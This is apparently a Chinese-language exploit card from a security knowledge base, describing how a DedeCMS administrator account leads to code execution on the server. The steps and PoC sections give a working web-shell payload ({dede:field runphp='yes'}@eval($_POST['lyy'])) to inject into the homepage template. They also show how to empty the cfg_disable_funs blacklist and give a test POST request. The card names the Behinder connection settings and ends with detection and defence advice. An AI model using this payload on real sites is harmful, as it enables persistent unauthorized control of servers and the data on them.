---
id: web-php-rce-dedecms-backend-template-runphp-eval-webshell
title: DedeCMS 后台模板编辑 runphp 代码执行：index.htm 写入 {dede:field runphp=yes}@eval + 清空 cfg_disable_funs 后首页即 Webshell
type: scenario
domain: web
path: web/php/rce
technique: dedecms-backend-template-runphp-eval-webshell
aliases:
- DedeCMS 模板 getshell
- dede:field runphp=yes
- 后台模板管理 RCE
- cfg_disable_funs 清空
- 首页一句话木马
- DedeCMS 后台 getshell
tags:
- php
- dedecms
- cms
- template
- eval
- runphp
- rce
- webshell
- backend
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V855
  verified_at: '2026-11-16T10:10:15+08:00'
  notes: 已对照 10140 原文与 12 张图片核对：后台模板管理 templates_main.php 可编辑 index.htm（img08/09），注入 {dede:field name='source' runphp='yes'}@eval(['lyy']);{/dede:field} 与原文一致；系统基本参数-其它选项 cfg_disable_funs 列表（img07）与卡片摘录一致；冰蝎 Shell Setting（URL index.php?upcache=1、密码 lyy、PHP_EVAL_XOR_BASE64，img10/11）连接成功，phpinfo 显示 Windows Server 2012 R2/PHP 5.6.30/D:/www/disable_functions 空。修正：原文仅提及清空 cfg_disable_funs，卡片原先称同时清空 cfg_disable_tags 与原文不符，已改为原文未提及；staging 与 knowledge 同步。原文无受影响版本区间（页面显示 dedecms PS1 疑为 SP1 笔误），不设 affected_versions 正确。未复跑。
---

## 一句话结论

拿到 DedeCMS 后台管理员权限后，即使「模板引擎功能」看起来被关闭，后台模板管理里的默认模板文件仍可编辑：在主页模板 `index.htm` 中插入 `{dede:field name='source' runphp='yes'}@eval($_POST['lyy']);{/dede:field}`，再到 系统设置→系统基本参数→其它选项 把「模板引擎禁用PHP函数」（`cfg_disable_funs`）清空并保存，访问首页 `index.php` 时模板引擎即执行 `eval`，首页 URL 变成一句话 Webshell 入口（原文用冰蝎连接成功）。

## 原理

- DedeCMS 模板引擎支持 `{dede:标签名 属性}` 形式的标签，其中 `runphp='yes'` 表示标签内容按 PHP 代码执行（模板引擎内部的 RunPHP 通道最终走到 `eval`）。因此只要能编辑模板文件，就能执行任意 PHP。
- 后台「模板管理 → 默认模板」列出并可修改各模板文件（原文当前模板组为 longguang，`index.htm` 为主页模板）；站点虽在系统设置里显示「模板引擎禁用 PHP 函数」，说明模板引擎实际存在且启用，只是相关功能入口被隐藏——源码中模板管理相关文件（`templates_main.php`、`templates_one.php` 等）仍在，可直接访问。
- `cfg_disable_funs` 是模板引擎的禁用函数串（原文默认包含 `phpinfo,eval,exec,passthru,shell_exec,system,proc_open,popen,curl_exec,...`）；原文把该配置清空保存后，模板引擎不再拦截这些函数，`@eval` 直接可用（同页相邻的 `cfg_disable_tags` 为禁用标签配置，原文未提及改动）。
- payload 使用 `@eval($_POST['lyy'])`：`@` 抑制错误，POST 参数 lyy 承载任意 PHP 代码；标签被模板解析后结果不落新文件，改的是既有首页模板，访问首页即触发，属于无文件落地的持久化方式。
- 与「模板引擎禁用函数」黑名单对抗：即便不能清空配置，也可以用变量函数/字符串拼接等绕过（另见 runphp 存储型注入卡中 `$cfg_disable_funs` 的变量函数绕过）。

## 触发条件

- 已取得 DedeCMS 后台管理员权限（原文经由源码泄露获得 admin 弱口令）。
- 后台模板管理可访问（`/admin目录/templates_main.php` 等），模板目录可写。
- 系统基本参数可修改，或已有其他方式绕过 `cfg_disable_funs`。
- 站点访问首页时使用被修改的模板（默认模板组）。

## 利用步骤

1. 登录后台，进入「模板管理 → 默认模板」，找到 `index.htm`（主页模板）点「修改」。
2. 在模板内容末尾插入：
   `{dede:field name='source' runphp='yes'}@eval($_POST['lyy']);{/dede:field}`
3. 保存模板。
4. 到「系统 → 系统基本参数 → 其它选项」，把「模板引擎禁用PHP函数」`cfg_disable_funs` 的内容清空并保存（原文仅删除禁用函数；同页的 `cfg_disable_tags` 未提及改动）。
5. 访问站点首页 `http://target:port/index.php`，以 POST 方式提交 `lyy=<PHP 代码>` 验证执行；原文用冰蝎（加密器 PHP_EVAL_XOR_BASE64、密码 lyy）以首页 URL 连接获得命令执行与文件管理。

## PoC

模板注入内容：

```text
{dede:field name='source' runphp='yes'}@eval($_POST['lyy']);{/dede:field}
```

访问与验证：

```text
POST /index.php HTTP/1.1
Host: target:9890
Content-Type: application/x-www-form-urlencoded

lyy=phpinfo();
```

原文后台修改模板（img10）与冰蝎连接首页（img11/img12）均验证成功：目标为 Windows Server 2012 R2、PHP 5.6、`DOCUMENT_ROOT=D:/www`、`disable_functions` 为空。本卡未复跑。

## 变体与关联

- **同引擎存储型注入**：会员模型字段 `fieldstring` 写入 `<field:xxx runphp=yes>` 再二次触发，见 [[web-php-rce-dedecms-field-tag-runphp-stored-injection]]（同一 RunPHP/eval sink，入口不同）。
- **后台标签源码编辑变体**：编辑 `include/taglib/mynews.lib.php` 并用 `substr_replace` 动态构造函数名绕过恶意代码检测，见 [[web-php-rce-dedecms-template-tag-source-substr-replace-waf-bypass]]。
- **后台文件管理变体**：写 `.htm` 模板配合 DedeInclude 执行 PHP，见 [[web-php-rce-dedecms-filemanage-htm-extension-blacklist-template-include]]。
- **其他 DedeCMS 后台文件写**：单页文件名模板编译、makehtml_homepage 位置文件写、homepageset 二阶写、文件管理路径穿越等，均为后台到 RCE 的不同入口。

## 检测与防御

- 检测：后台请求修改模板（`templates_main.php`/`templates_one.php`）时模板内容出现 `runphp`、`eval`、`$_POST`/`$_GET`、`assert` 等；`cfg_disable_funs`/`cfg_disable_tags` 被清空；`index.htm` 等模板文件的修改时间异常变化；首页出现异常 POST 访问与冰蝎流量特征。
- 防御：后台强制复杂口令并限制来源 IP；删除/隐藏无用后台功能（模板管理、标签源码、文件管理）；对模板编辑内容做白名单与危险标签拦截；`disable_functions` 与模板黑名单只能算基线，不能替代对模板编辑权限的管控；对模板目录做文件完整性监控。
- 修复：升级 DedeCMS 并对后台模板/标签编辑功能做访问控制。
